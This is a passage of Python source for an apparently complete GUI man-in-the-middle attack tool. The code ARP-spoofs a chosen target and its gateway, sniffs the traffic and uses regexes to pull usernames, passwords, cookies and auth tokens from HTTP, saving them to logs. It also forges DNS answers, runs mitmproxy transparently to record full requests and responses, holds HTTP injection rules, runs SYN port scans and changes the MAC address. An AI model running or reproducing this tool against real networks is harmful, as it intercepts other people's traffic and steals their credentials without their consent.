                        start_pos = self.logbox.search(search_text, start_pos, stopindex="end")
                        if not start_pos:
                            break
                        end_pos = f"{start_pos}+{len(search_text)}c"
                        self.logbox.tag_add("search", start_pos, end_pos)
                        start_pos = end_pos
                    
                    self.logbox.tag_config("search", background="yellow", foreground="black")
                    self.log(f"[+] Found '{search_text}' in log", "success")
                else:
                    self.log(f"[!] '{search_text}' not found", "error")
        
        ctk.CTkButton(find_window, text="Search", command=do_search).pack(pady=5)

    def setup_packet_analysis_tab(self):
        """Setup the packet analysis tab with captured packets list"""
        frame = ctk.CTkFrame(self.tab_packets)
        frame.pack(pady=10, padx=10, fill="both", expand=True)
        
        # Title
        ctk.CTkLabel(frame, 
                    text="Captured Packet Analysis", 
                    font=("Arial", 16, "bold")).pack(pady=10)
        
        # Controls frame
        controls_frame = ctk.CTkFrame(frame)
        controls_frame.pack(pady=5, fill="x")
        
        ctk.CTkButton(controls_frame, text="Clear All Packets", 
                     command=self.clear_captured_packets).pack(side="left", padx=5)
        ctk.CTkButton(controls_frame, text="Save All Packets", 
                     command=self.save_all_packets).pack(side="left", padx=5)
        ctk.CTkButton(controls_frame, text="Export to PCAP", 
                     command=self.export_to_pcap).pack(side="left", padx=5)
        
        # Packet list with scrollbar
        list_frame = ctk.CTkFrame(frame)
        list_frame.pack(pady=10, fill="both", expand=True)
        
        # Create a listbox for packets
        self.packet_listbox = ctk.CTkTextbox(list_frame, height=300, font=("Consolas", 10))
        scrollbar = ctk.CTkScrollbar(list_frame, command=self.packet_listbox.yview)
        
        self.packet_listbox.grid(row=0, column=0, sticky="nsew")
        scrollbar.grid(row=0, column=1, sticky="ns")
        
        list_frame.grid_rowconfigure(0, weight=1)
        list_frame.grid_columnconfigure(0, weight=1)
        
        self.packet_listbox.configure(yscrollcommand=scrollbar.set)
        self.packet_listbox.configure(state="disabled")
        
        # Bind double-click to view packet details
        self.packet_listbox.bind("<Double-Button-1>", self.on_packet_double_click)
        
        # Add context menu to packet list
        self.setup_packet_list_context_menu()

    def setup_packet_list_context_menu(self):
        """Add right-click context menu to packet list"""
        self.packet_list_menu = Menu(self.packet_listbox, tearoff=0)
        self.packet_list_menu.add_command(label="View Details", command=self.view_selected_packet)
        self.packet_list_menu.add_command(label="Copy Summary", command=self.copy_packet_summary)
        self.packet_list_menu.add_command(label="Delete", command=self.delete_selected_packet)
        self.packet_list_menu.add_separator()
        self.packet_list_menu.add_command(label="Analyze Protocol", command=self.analyze_selected_packet)
        
        # Bind right-click to show menu
        self.packet_listbox.bind("<Button-3>", self.show_packet_list_menu)

    def show_packet_list_menu(self, event):
        """Show context menu on right-click"""
        try:
            self.packet_list_menu.tk_popup(event.x_root, event.y_root)
        finally:
            self.packet_list_menu.grab_release()

    def on_packet_double_click(self, event):
        """Handle double-click on packet in list"""
        self.view_selected_packet()

    def view_selected_packet(self):
        """View details of selected packet"""
        try:
            # Get selected packet index
            selection = self.packet_listbox.tag_ranges("sel")
            if selection:
                start_index = self.packet_listbox.index("sel.first")
                line_num = int(start_index.split('.')[0])
                
                if 0 <= line_num - 1 < len(self.captured_packets):
                    packet_data, packet_bytes = self.captured_packets[line_num - 1]
                    PacketViewer(self, packet_data, packet_bytes)
        except Exception as e:
            self.log(f"[!] Error viewing packet: {e}", "error")

    def copy_packet_summary(self):
        """Copy packet summary to clipboard"""
        try:
            selection = self.packet_listbox.tag_ranges("sel")
            if selection:
                selected_text = self.packet_listbox.get("sel.first", "sel.last")
                pyperclip.copy(selected_text)
                self.log("[+] Packet summary copied to clipboard", "success")
        except Exception as e:
            self.log(f"[!] Error copying packet: {e}", "error")

    def delete_selected_packet(self):
        """Delete selected packet from list"""
        try:
            selection = self.packet_listbox.tag_ranges("sel")
            if selection:
                start_index = self.packet_listbox.index("sel.first")
                line_num = int(start_index.split('.')[0])
                
                if 0 <= line_num - 1 < len(self.captured_packets):
                    # Remove from list and update display
                    del self.captured_packets[line_num - 1]
                    self.update_packet_list_display()
                    self.log("[+] Packet deleted", "success")
        except Exception as e:
            self.log(f"[!] Error deleting packet: {e}", "error")

    def analyze_selected_packet(self):
        """Perform deep analysis on selected packet"""
        try:
            selection = self.packet_listbox.tag_ranges("sel")
            if selection:
                start_index = self.packet_listbox.index("sel.first")
                line_num = int(start_index.split('.')[0])
                
                if 0 <= line_num - 1 < len(self.captured_packets):
                    packet_data, packet_bytes = self.captured_packets[line_num - 1]
                    self.perform_deep_packet_analysis(packet_data)
        except Exception as e:
            self.log(f"[!] Error analyzing packet: {e}", "error")

    def perform_deep_packet_analysis(self, packet):
        """Perform deep analysis on a packet"""
        analysis_window = ctk.CTkToplevel(self)
        analysis_window.title("Deep Packet Analysis")
        analysis_window.geometry("800x600")
        
        analysis_text = ctk.CTkTextbox(analysis_window, font=("Consolas", 10))
        analysis_text.pack(fill="both", expand=True, padx=10, pady=10)
        
        analysis_result = self.analyze_packet_deep(packet)
        analysis_text.insert("1.0", analysis_result)
        analysis_text.configure(state="disabled")

    def analyze_packet_deep(self, packet):
        """Perform deep analysis of a packet"""
        analysis = []
        analysis.append("=== DEEP PACKET ANALYSIS ===")
        analysis.append(f"Time: {datetime.fromtimestamp(packet.time).strftime('%Y-%m-%d %H:%M:%S.%f')}")
        
        # Analyze each layer
        for i in range(len(packet.layers())):
            layer = packet.getlayer(i)
            if layer:
                analysis.append(f"\n--- Layer {i}: {layer.name} ---")
                for field in layer.fields:
                    value = getattr(layer, field, None)
                    analysis.append(f"{field}: {value}")
        
        # Special analysis for specific protocols
        if packet.haslayer(TCP):
            tcp = packet[TCP]
            analysis.append("\n=== TCP ANALYSIS ===")
            analysis.append(f"Sequence: {tcp.seq}, Acknowledgment: {tcp.ack}")
            analysis.append(f"Window: {tcp.window}, Checksum: {tcp.chksum}")
            
            # Flags analysis
            flags = []
            if tcp.flags & 0x01: flags.append("FIN")
            if tcp.flags & 0x02: flags.append("SYN")
            if tcp.flags & 0x04: flags.append("RST")
            if tcp.flags & 0x08: flags.append("PSH")
            if tcp.flags & 0x10: flags.append("ACK")
            if tcp.flags & 0x20: flags.append("URG")
            if tcp.flags & 0x40: flags.append("ECE")
            if tcp.flags & 0x80: flags.append("CWR")
            analysis.append(f"Flags: {', '.join(flags)}")
        
        if packet.haslayer(HTTPRequest):
            http_req = packet[HTTPRequest]
            analysis.append("\n=== HTTP REQUEST ANALYSIS ===")
            analysis.append(f"Method: {http_req.Method.decode()}")
            analysis.append(f"Path: {http_req.Path.decode()}")
            analysis.append(f"Host: {http_req.Host.decode()}")
        
        return "\n".join(analysis)

    def clear_captured_packets(self):
        """Clear all captured packets"""
        self.captured_packets = []
        self.update_packet_list_display()
        self.log("[+] Cleared all captured packets", "success")

    def save_all_packets(self):
        """Save all captured packets to files"""
        try:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            folder = os.path.join(PACKET_DIR, f"capture_{timestamp}")
            os.makedirs(folder, exist_ok=True)
            
            for i, (packet_data, packet_bytes) in enumerate(self.captured_packets):
                filename = os.path.join(folder, f"packet_{i:04d}.txt")
                with open(filename, 'w') as f:
                    f.write(f"Time: {datetime.fromtimestamp(packet_data.time)}\n")
                    f.write(f"Summary: {packet_data.summary()}\n")
                    if packet_bytes:
                        f.write(f"Hex: {packet_bytes.hex()}\n")
            
            self.log(f"[+] Saved {len(self.captured_packets)} packets to {folder}", "success")
        except Exception as e:
            self.log(f"[!] Error saving packets: {e}", "error")

    def export_to_pcap(self):
        """Export captured packets to PCAP format"""
        try:
            from scapy.utils import wrpcap
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = os.path.join(PACKET_DIR, f"capture_{timestamp}.pcap")
            
            # Extract just the packet objects for writing
            packets_to_save = [p[0] for p in self.captured_packets]
            wrpcap(filename, packets_to_save)
            
            self.log(f"[+] Exported {len(packets_to_save)} packets to {filename}", "success")
        except Exception as e:
            self.log(f"[!] Error exporting to PCAP: {e}", "error")

    def update_packet_list_display(self):
        """Update the packet list display"""
        self.packet_listbox.configure(state="normal")
        self.packet_listbox.delete("1.0", "end")
        
        for i, (packet, _) in enumerate(self.captured_packets):
            timestamp = datetime.fromtimestamp(packet.time).strftime("%H:%M:%S.%f")[:-3]
            self.packet_listbox.insert("end", f"{i+1:4d}. [{timestamp}] {packet.summary()}\n")
        
        self.packet_listbox.configure(state="disabled")

    def clear_log(self):
        """Clear the log display"""
        self.logbox.delete("1.0", "end")

    def save_log(self):
        """Save the current log to a file"""
        filename = f"{LOG_DIR}/log_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        try:
            content = self.logbox.get("1.0", "end")
            if self.log_encrypt.get():
                content = self.cipher_suite.encrypt(content.encode()).decode()
            with open(filename, "w") as f:
                f.write(content)
            self.log(f"[+] Log saved to {filename}", "success")
        except Exception as e:
            self.log(f"[!] Error saving log: {e}", "error")

    def scan_network(self):
        """Scan the local network for devices"""
        self.log("[+] Scanning local network...", "info")
        
        # Get gateway IP
        gateway_ip = self.gateway_ip.get().strip()
        if not gateway_ip:
            gateway_ip = self.get_default_gateway()
            if not gateway_ip:
                self.log("[!] Could not detect gateway IP. Please enter it manually.", "error")
                return
        
        # Determine IP range from gateway
        ip_parts = gateway_ip.split('.')
        if len(ip_parts) != 4:
            self.log("[!] Invalid gateway IP format", "error")
            return
            
        ip_range = f"{ip_parts[0]}.{ip_parts[1]}.{ip_parts[2]}.1/24"
        self.log(f"Scanning range: {ip_range}", "info")
        
        try:
            # Create ARP request packet
            arp_request = ARP(pdst=ip_range)
            broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
            arp_request_broadcast = broadcast / arp_request
            
            # Send the packet and get responses
            answered_list = srp(arp_request_broadcast, timeout=2, iface=self.iface, verbose=False)[0]
            
            self.targets.clear()
            target_ips = []
            
            for element in answered_list:
                ip = element[1].psrc
                mac = element[1].hwsrc
                self.targets.append((ip, mac))
                
                if ip != gateway_ip:  # Don't include gateway in target list
                    target_ips.append(ip)
                    
                vendor = self.get_mac_vendor(mac)
                geo = self.get_ip_geolocation(ip)
                self.log(f"Found: {ip} ({mac}) - {vendor} - {geo}", "info")
            
            # Update target dropdown
            self.target_menu.configure(values=target_ips)
            if target_ips:
                self.target_menu.set(target_ips[0])
            
            # Update gateway field
            self.gateway_ip.delete(0, 'end')
            self.gateway_ip.insert(0, gateway_ip)
            
            self.log(f"[+] Found {len(target_ips)} targets", "success")
            
        except Exception as e:
            self.log(f"[!] Scan error: {e}", "error")
            # Try alternative scanning method
            self.alternative_network_scan(gateway_ip)

    def alternative_network_scan(self, gateway_ip):
        """Alternative network scanning method if the primary one fails"""
        self.log("[+] Trying alternative scan method...", "info")
        try:
            # Use arping for a simpler scan
            ans, unans = arping(f"{gateway_ip}/24", iface=self.iface, timeout=2, verbose=False)
            
            self.targets.clear()
            target_ips = []
            
            for s, r in ans:
                ip = r.psrc
                mac = r.hwsrc
                self.targets.append((ip, mac))
                
                if ip != gateway_ip:  # Don't include gateway in target list
                    target_ips.append(ip)
                    
                vendor = self.get_mac_vendor(mac)
                geo = self.get_ip_geolocation(ip)
                self.log(f"Found: {ip} ({mac}) - {vendor} - {geo}", "info")
            
            # Update target dropdown
            self.target_menu.configure(values=target_ips)
            if target_ips:
                self.target_menu.set(target_ips[0])
                
            self.log(f"[+] Found {len(target_ips)} targets with alternative method", "success")
            
        except Exception as e:
            self.log(f"[!] Alternative scan also failed: {e}", "error")

    def get_default_gateway(self):
        """Get the default gateway IP address"""
        try:
            # Try using netifaces first
            if netifaces:
                gateways = netifaces.gateways()
                default_gateway = gateways.get('default', {})
                if netifaces.AF_INET in default_gateway:
                    return default_gateway[netifaces.AF_INET][0]
            
            # Fallback to system commands
            if platform.system().lower() == "windows":
                # Use ipconfig on Windows
                result = subprocess.run(['ipconfig'], capture_output=True, text=True)
                lines = result.stdout.split('\n')
                for line in lines:
                    if 'Default Gateway' in line:
                        parts = line.split(':')
                        if len(parts) > 1:
                            gateway = parts[1].strip()
                            if gateway and gateway != '::':
                                return gateway
            else:
                # Use ip route on Linux/Mac
                result = subprocess.run(['ip', 'route'], capture_output=True, text=True)
                lines = result.stdout.split('\n')
                for line in lines:
                    if 'default via' in line:
                        parts = line.split()
                        return parts[2]
                        
        except Exception as e:
            self.log(f"[!] Gateway detection error: {e}", "error")
        
        return None

    def get_mac(self, ip):
        """Get MAC address for a given IP"""
        try:
            # Check if we already have this IP in our scan results
            for target_ip, target_mac in self.targets:
                if target_ip == ip:
                    return target_mac
            
            # If not found, try to resolve it
            ans, _ = arping(ip, timeout=2, iface=self.iface, verbose=False)
            for s, r in ans:
                return r[Ether].src
        except:
            pass
        return None

    def get_mac_vendor(self, mac):
        """Get vendor information for a MAC address"""
        try:
            # Use local OUI database first
            oui_prefix = mac.upper().replace(':', '')[:6]
            vendor = self.get_oui_vendor(oui_prefix)
            if vendor != "Unknown":
                return vendor
                
            # Fallback to API
            url = f"https://api.macvendors.com/{mac}"
            response = requests.get(url, timeout=3)
            if response.status_code == 200:
                return response.text
        except:
            pass
        return "Unknown vendor"

    def get_oui_vendor(self, oui_prefix):
        """Get vendor from local OUI database"""
        # This is a small subset of common OUIs
        oui_db = {
            "000C29": "VMware",
            "001C14": "Apple",
            "00248C": "Samsung",
            "0050F2": "Microsoft",
            "080027": "PCS Systemtechnik",
            "0C4DE9": "Apple",
            "145A05": "Apple",
            "1C1B68": "Samsung",
            "246968": "TP-Link",
            "28924A": "Belkin",
            "3C5AB4": "Google",
            "5C3C27": "Samsung",
            "6C2E85": "Samsung",
            "7C6D62": "Apple",
            "8C8590": "Apple",
            "A4C361": "Apple",
            "B827EB": "Raspberry Pi",
            "D0C5F3": "Apple",
            "F0DCE2": "Apple",
            "F4F5D8": "Google",
            "FCFC48": "Apple"
        }
        return oui_db.get(oui_prefix, "Unknown")

    def spoof(self, target_ip, target_mac, spoof_ip):
        """Send ARP spoofing packet"""
        packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
        send(packet, iface=self.iface, verbose=False)

    def restore(self, dst_ip, dst_mac, src_ip, src_mac):
        """Restore ARP tables to normal"""
        packet = ARP(op=2, pdst=dst_ip, hwdst=dst_mac, psrc=src_ip, hwsrc=src_mac)
        send(packet, count=4, iface=self.iface, verbose=False)

    def toggle_attack(self):
        """Toggle MITM attack on/off"""
        if not self.running:
            self.start_attack()
        else:
            self.stop_attack()

    def start_attack(self):
        """Start the MITM attack"""
        target_ip = self.target_menu.get()
        gateway_ip = self.gateway_ip.get()
        
        if not re.match(r"\d+\.\d+\.\d+\.\d+", target_ip):
            self.log("[!] Invalid target IP.", "error")
            return
        
        self.running = True
        self.start_button.configure(text="Stop MITM Attack", fg_color="red")
        
        self.log("[+] Resolving MAC addresses...", "info")
        self.target_mac = self.get_mac(target_ip) or self.mac_entry.get()
        self.gateway_mac = self.get_mac(gateway_ip)
        
        if not self.target_mac or not self.gateway_mac:
            self.log("[!] MAC resolution failed.", "error")
            self.stop_attack()
            return
        
        self.log(f"[+] Target MAC: {self.target_mac}", "highlight")
        self.log(f"[+] Gateway MAC: {self.gateway_mac}", "highlight")
        
        # Start attack threads
        threading.Thread(target=self.arp_spoof_loop, args=(target_ip, gateway_ip), daemon=True).start()
        threading.Thread(target=self.sniff_packets, daemon=True).start()
        
        if self.dns_spoof.get():
            threading.Thread(target=self.dns_spoof_attack, daemon=True).start()
        
        self.start_proxy()
        self.log("[+] MITM attack started successfully!", "success")

    def stop_attack(self):
        """Stop the MITM attack"""
        self.running = False
        self.start_button.configure(text="Start MITM Attack", fg_color="#1f6aa5")
        
        target_ip = self.target_menu.get()
        gateway_ip = self.gateway_ip.get()
        
        if hasattr(self, 'target_mac') and hasattr(self, 'gateway_mac'):
            self.log("[+] Restoring network...", "info")
            self.restore(target_ip, self.target_mac, gateway_ip, self.gateway_mac)
            self.restore(gateway_ip, self.gateway_mac, target_ip, self.target_mac)
        
        self.stop_proxy()
        self.log("[+] MITM attack stopped", "info")

    def arp_spoof_loop(self, target_ip, gateway_ip):
        """Continuous ARP spoofing loop"""
        self.log("[+] Starting ARP spoofing...", "info")
        while self.running:
            try:
                self.spoof(target_ip, self.target_mac, gateway_ip)
                self.spoof(gateway_ip, self.gateway_mac, target_ip)
                time.sleep(2)
            except Exception as e:
                self.log(f"[!] ARP spoof error: {e}", "error")
                time.sleep(5)

    def sniff_packets(self):
        """Start packet sniffing"""
        self.log("[+] Starting packet sniffer...", "info")
        sniff(prn=self.process_packet, store=False, iface=self.iface, 
              filter="tcp or udp or icmp or arp", stop_filter=lambda x: not self.running)

    def process_packet(self, packet):
        """Process captured packets and store for analysis"""
        try:
            # Store the packet for later analysis
            packet_bytes = bytes(packet) if hasattr(packet, '__bytes__') else None
            self.captured_packets.append((packet, packet_bytes))
            
            # Update the packet list display if we're on that tab
            if hasattr(self, 'packet_listbox') and self.packet_listbox:
                self.update_packet_list_display()
            
            if packet.haslayer(IP):
                src_ip = packet[IP].src
                dst_ip = packet[IP].dst
                proto = packet[IP].proto
                
                # Process different protocol layers
                if packet.haslayer(TCP):
                    self.process_tcp_packet(packet, src_ip, dst_ip)
                elif packet.haslayer(UDP):
                    self.process_udp_packet(packet, src_ip, dst_ip)
                elif packet.haslayer(ICMP):
                    self.process_icmp_packet(packet, src_ip, dst_ip)
                elif packet.haslayer(ARP):
                    self.process_arp_packet(packet)
                
                # Put packet in queue for other processing
                self.packet_queue.put(packet)
        except Exception as e:
            self.log(f"[!] Packet processing error: {e}", "error")

    def process_tcp_packet(self, packet, src_ip, dst_ip):
        """Process TCP packets"""
        sport = packet[TCP].sport
        dport = packet[TCP].dport
        flags = packet[TCP].flags
        
        if packet.haslayer(http.HTTPRequest):
            self.process_http_request(packet)
        elif packet.haslayer(http.HTTPResponse):
            self.process_http_response(packet)
        
        self.log(f"[TCP] {src_ip}:{sport} -> {dst_ip}:{dport} Flags: {flags}", "info")

    def process_udp_packet(self, packet, src_ip, dst_ip):
        """Process UDP packets"""
        sport = packet[UDP].sport
        dport = packet[UDP].dport
        
        if packet.haslayer(DNSQR):
            self.process_dns_query(packet)
        elif packet.haslayer(DNSRR):
            self.process_dns_response(packet)
            
        self.log(f"[UDP] {src_ip}:{sport} -> {dst_ip}:{dport}", "info")

    def process_icmp_packet(self, packet, src_ip, dst_ip):
        """Process ICMP packets"""
        icmp_type = packet[ICMP].type
        self.log(f"[ICMP] {src_ip} -> {dst_ip} Type: {icmp_type}", "info")

    def process_arp_packet(self, packet):
        """Process ARP packets"""
        op = "request" if packet[ARP].op == 1 else "reply"
        self.log(f"[ARP] {packet[ARP].psrc} -> {packet[ARP].pdst} ({op})", "info")

    def process_http_request(self, packet):
        """Process HTTP requests"""
        http_layer = packet[http.HTTPRequest].fields
        host = http_layer.get('Host', '')
        path = http_layer.get('Path', '').decode()
        method = http_layer.get('Method', '').decode()
        
        self.log(f"[HTTP] {method} {host}{path}", "highlight")
        
        # Check for credentials
        if packet.haslayer(Raw):
            raw = packet[Raw].load.decode(errors='ignore')
            self.extract_credentials(raw)

    def process_http_response(self, packet):
        """Process HTTP responses"""
        if packet.haslayer(Raw):
            raw = packet[Raw].load.decode(errors='ignore')
            self.extract_cookies(raw)
            self.extract_auth_tokens(raw)

    def process_dns_query(self, packet):
        """Process DNS queries"""
        queried = packet[DNSQR].qname.decode()
        self.log(f"[DNS] Query: {queried}", "info")
        
        # DNS spoofing logic
        if self.dns_spoof.get() and any(domain in queried for domain in self.dns_spoof_rules):
            spoof_ip = self.dns_spoof_rules.get(queried, "192.168.1.100")
            spoofed_pkt = IP(dst=packet[IP].src, src=packet[IP].dst) / \
                          UDP(dport=packet[UDP].sport, sport=packet[UDP].dport) / \
                          DNS(id=packet[DNS].id, qr=1, aa=1, qd=packet[DNS].qd, 
                              an=DNSRR(rrname=packet[DNS].qd.qname, ttl=10, rdata=spoof_ip))
            send(spoofed_pkt, verbose=False)

    def process_dns_response(self, packet):
        """Process DNS responses"""
        for x in range(packet[DNS].ancount):
            self.log(f"[DNS] Answer: {packet[DNSRR][x].rrname.decode()} -> {packet[DNSRR][x].rdata}", "info")

    def process_dns_packet(self, packet):
        """Process DNS packets for spoofing"""
        try:
            if packet.haslayer(DNSQR):  # DNS Query Record
                queried_domain = packet[DNSQR].qname.decode()
                self.log(f"[DNS] Query detected for: {queried_domain}", "info")
                
                # Check if this domain should be spoofed
                for domain, spoof_ip in self.dns_spoof_rules.items():
                    if domain in queried_domain:
                        # Craft spoofed DNS response
                        spoofed_pkt = IP(dst=packet[IP].src, src=packet[IP].dst) / \
                                    UDP(dport=packet[UDP].sport, sport=53) / \
                                    DNS(id=packet[DNS].id, qr=1, aa=1, qd=packet[DNS].qd, 
                                        an=DNSRR(rrname=packet[DNS].qd.qname, ttl=10, rdata=spoof_ip))
                        
                        send(spoofed_pkt, iface=self.iface, verbose=False)
                        self.log(f"[DNS] Spoofed response sent: {queried_domain} -> {spoof_ip}", "success")
                        break
                        
        except Exception as e:
            self.log(f"[!] DNS processing error: {e}", "error")

    def extract_credentials(self, text):
        """Extract credentials from HTTP traffic"""
        creds = re.findall(r'(username|user|email|login)[=:\s\"\']*([^&\s\"\']+)', text, re.I)
        pwds = re.findall(r'(password|pass|pwd)[=:\s\"\']*([^&\s\"\']+)', text, re.I)
        
        if creds or pwds:
            self.log("[!] CREDENTIALS FOUND:", "warning")
            for c in creds:
                self.log(f"    {c[0]}: {c[1]}", "warning")
            for p in pwds:
                self.log(f"    {p[0]}: {p[1]}", "warning")
            
            self.write_json_log({
                'type': 'credentials',
                'creds': creds,
                'pwds': pwds,
                'timestamp': datetime.now().isoformat()
            })

    def extract_cookies(self, text):
        """Extract cookies from HTTP responses"""
        cookies = re.findall(r'Set-Cookie:\s*([^\r\n]+)', text, re.I)
        if cookies:
            self.log("[!] COOKIES FOUND:", "warning")
            for cookie in cookies:
                self.log(f"    {cookie}", "warning")
            
            self.write_json_log({
                'type': 'cookies',
                'cookies': cookies,
                'timestamp': datetime.now().isoformat()
            })

    def extract_auth_tokens(self, text):
        """Extract authentication tokens from HTTP traffic"""
        tokens = re.findall(r'(token|access_token|refresh_token)[=:\s\"\']*([^&\s\"\']+)', text, re.I)
        if tokens:
            self.log("[!] AUTH TOKENS FOUND:", "warning")
            for token in tokens:
                self.log(f"    {token[0]}: {token[1]}", "warning")
            
            self.write_json_log({
                'type': 'tokens',
                'tokens': tokens,
                'timestamp': datetime.now().isoformat()
            })

    def write_json_log(self, data):
        """Write intercepted data to JSON log file"""
        try:
            ts = datetime.now().strftime('%Y%m%d_%H%M%S')
            filename = f"{LOG_DIR}/intercept_{ts}.json"
            
            if self.log_encrypt.get():
                data = self.cipher_suite.encrypt(json.dumps(data).encode()).decode()
            
            with open(filename, 'w') as f:
                if self.log_encrypt.get():
                    f.write(data)
                else:
                    json.dump(data, f, indent=4)
            
            self.log(f"[+] Data written to {filename}", "success")
        except Exception as e:
            self.log(f"[!] Error writing log: {e}", "error")

    def start_proxy(self):
        """Start mitmproxy for advanced traffic manipulation"""
        self.log("[+] Starting mitmproxy...", "info")
        try:
            script = """
import json
from mitmproxy import http
from datetime import datetime
import os

def request(flow: http.HTTPFlow):
    log_entry = {
        "timestamp": datetime.now().isoformat(),
        "type": "request",
        "url": flow.request.pretty_url,
        "method": flow.request.method,
        "headers": dict(flow.request.headers),
        "content": flow.request.get_text()
    }
    save_log(log_entry)

def response(flow: http.HTTPFlow):
    log_entry = {
        "timestamp": datetime.now().isoformat(),
        "type": "response",
        "status": flow.response.status_code,
        "headers": dict(flow.response.headers),
        "content": flow.response.get_text()
    }
    save_log(log_entry)

def save_log(entry):
    try:
        os.makedirs('logs', exist_ok=True)
        fname = f"logs/proxy_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(fname, "w") as f:
            json.dump(entry, f, indent=4)
    except:
        pass
"""
            with open("mitm_temp_script.py", "w") as f:
                f.write(script)

            self.proxy_process = subprocess.Popen(
                ["mitmdump", "-s", "mitm_temp_script.py", "--mode", "transparent"],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE
            )
            self.log("[+] mitmproxy started successfully", "success")
        except Exception as e:
            self.log(f"[!] Error starting proxy: {e}", "error")

    def stop_proxy(self):
        """Stop mitmproxy"""
        if self.proxy_process:
            try:
                self.log("[+] Stopping mitmproxy...", "info")
                self.proxy_process.terminate()
                self.proxy_process.wait(timeout=5)
                self.proxy_process = None
                self.log("[+] mitmproxy stopped", "success")
            except Exception as e:
                self.log(f"[!] Error stopping proxy: {e}", "error")

    def dns_spoof_attack(self):
        """DNS spoofing attack thread"""
        self.log("[+] Starting DNS spoofing...", "info")
        while self.running:
            try:
                sniff(filter="udp and port 53", 
                    prn=lambda pkt: self.process_dns_packet(pkt),
                    store=False, 
                    iface=self.iface, 
                    timeout=1)
            except Exception as e:
                self.log(f"[!] DNS spoof error: {e}", "error")
                time.sleep(1)

    def add_dns_spoof_rule(self):
        """Add a DNS spoofing rule"""
        domain = self.dns_domain.get()
        ip = self.dns_ip.get()
        
        if domain and ip:
            self.dns_spoof_rules[domain] = ip
            self.log(f"[+] Added DNS spoof rule: {domain} -> {ip}", "success")
        else:
            self.log("[!] Invalid DNS rule", "error")

    def add_http_injection_rule(self):
        """Add an HTTP injection rule"""
        url = self.http_url.get()
        payload = self.http_payload.get()
        
        if url and payload:
            self.http_inject_rules[url] = payload
            self.log(f"[+] Added HTTP injection rule: {url} -> {payload}", "success")
        else:
            self.log("[!] Invalid injection rule", "error")

    def send_custom_packet(self):
        """Send a custom crafted packet"""
        proto = self.packet_proto.get()
        src = self.packet_src.get()
        dst = self.packet_dst.get()
        payload = self.packet_payload.get()
        
        try:
            if proto == "TCP":
                pkt = IP(src=src, dst=dst)/TCP()/payload
            elif proto == "UDP":
                pkt = IP(src=src, dst=dst)/UDP()/payload
            elif proto == "ICMP":
                pkt = IP(src=src, dst=dst)/ICMP()/payload
            elif proto == "ARP":
                pkt = Ether()/ARP(psrc=src, pdst=dst)/payload
            
            send(pkt, iface=self.iface, verbose=False)
            self.log(f"[+] Sent {proto} packet: {src} -> {dst}", "success")
        except Exception as e:
            self.log(f"[!] Packet send error: {e}", "error")

    def run_port_scan(self):
        """Run a port scan on the target"""
        target = self.target_menu.get()
        if not target:
            self.log("[!] No target selected", "error")
            return
        
        self.log(f"[+] Scanning ports on {target}...", "info")
        
        try:
            nm = nmap.PortScanner()
            nm.scan(target, arguments='-sS -T4 -F')
            
            for host in nm.all_hosts():
                self.log(f"Host: {host} ({nm[host].hostname()})", "highlight")
                for proto in nm[host].all_protocols():
                    self.log(f"Protocol: {proto}", "info")
                    ports = nm[host][proto].keys()
                    for port in sorted(ports):
                        state = nm[host][proto][port]['state']
                        service = nm[host][proto][port]['name']
                        self.log(f"  {port}/tcp {state} {service}", "info")
        except Exception as e:
            self.log(f"[!] Port scan error: {e}", "error")

    def run_whois(self):
        """Perform WHOIS lookup on target"""
        target = self.target_menu.get()
        if not target:
            self.log("[!] No target selected", "error")
            return
        
        self.log(f"[+] Running WHOIS lookup for {target}...", "info")
        
        try:
            w = whois.whois(target)
            self.log(f"Domain: {w.domain_name}", "highlight")
            self.log(f"Registrar: {w.registrar}", "info")
            self.log(f"Creation date: {w.creation_date}", "info")
            self.log(f"Expiration date: {w.expiration_date}", "info")
            self.log(f"Name servers: {w.name_servers}", "info")
        except Exception as e:
            self.log(f"[!] WHOIS error: {e}", "error")

    def run_dns_lookup(self):
        """Perform DNS lookups on target"""
        target = self.target_menu.get()
        if not target:
            self.log("[!] No target selected", "error")
            return
        
        self.log(f"[+] Running DNS lookups for {target}...", "info")
        
        try:
            # A record
            answers = dns.resolver.resolve(target, 'A')
            for rdata in answers:
                self.log(f"A: {rdata.address}", "info")
            
            # MX records
            try:
                answers = dns.resolver.resolve(target, 'MX')
                for rdata in answers:
                    self.log(f"MX: {rdata.exchange} ({rdata.preference})", "info")
            except:
                pass
        except Exception as e:
            self.log(f"[!] DNS lookup error: {e}", "error")

    def run_ping(self):
        """Ping the target"""
        target = self.target_menu.get()
        if not target:
            self.log("[!] No target selected", "error")
            return
        
        self.log(f"[+] Pinging {target}...", "info")
        
        try:
            if platform.system().lower() == "windows":
                cmd = ["ping", "-n", "4", target]
            else:
                cmd = ["ping", "-c", "4", target]
            
            output = subprocess.check_output(cmd).decode()
            self.log(output, "info")
        except Exception as e:
            self.log(f"[!] Ping error: {e}", "error")

    def change_mac_address(self):
        """Change the MAC address of the interface"""
        new_mac = self.new_mac.get()
        if not new_mac:
            self.log("[!] No MAC address specified", "error")
            return
        
        try:
            if platform.system().lower() == "windows":
                subprocess.call(f"netsh interface set interface \"{self.iface}\" admin=disable", shell=True)
                subprocess.call(f"reg add HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\Class\\{{4D36E972-E325-11CE-BFC1-08002BE10318}} /v NetworkAddress /d {new_mac.replace(':', '')} /f", shell=True)
                subprocess.call(f"netsh interface set interface \"{self.iface}\" admin=enable", shell=True)
            else:
                subprocess.call(f"ifconfig {self.iface} down", shell=True)
                subprocess.call(f"ifconfig {self.iface} hw ether {new_mac}", shell=True)
                subprocess.call(f"ifconfig {self.iface} up", shell=True)
            
            self.log(f"[+] Changed MAC address to {new_mac}", "success")
            self.mac_label.configure(text=f"MAC: {new_mac}")
        except Exception as e:
            self.log(f"[!] MAC change error: {e}", "error")

    def random_mac_address(self):
        """Generate a random MAC address"""
        mac = [0x00, 0x16, 0x3e,
               random.randint(0x00, 0x7f),
               random.randint(0x00, 0xff),
               random.randint(0x00, 0xff)]
        new_mac = ':'.join(map(lambda x: "%02x" % x, mac))
        self.new_mac.delete(0, 'end')
        self.new_mac.insert(0, new_mac)
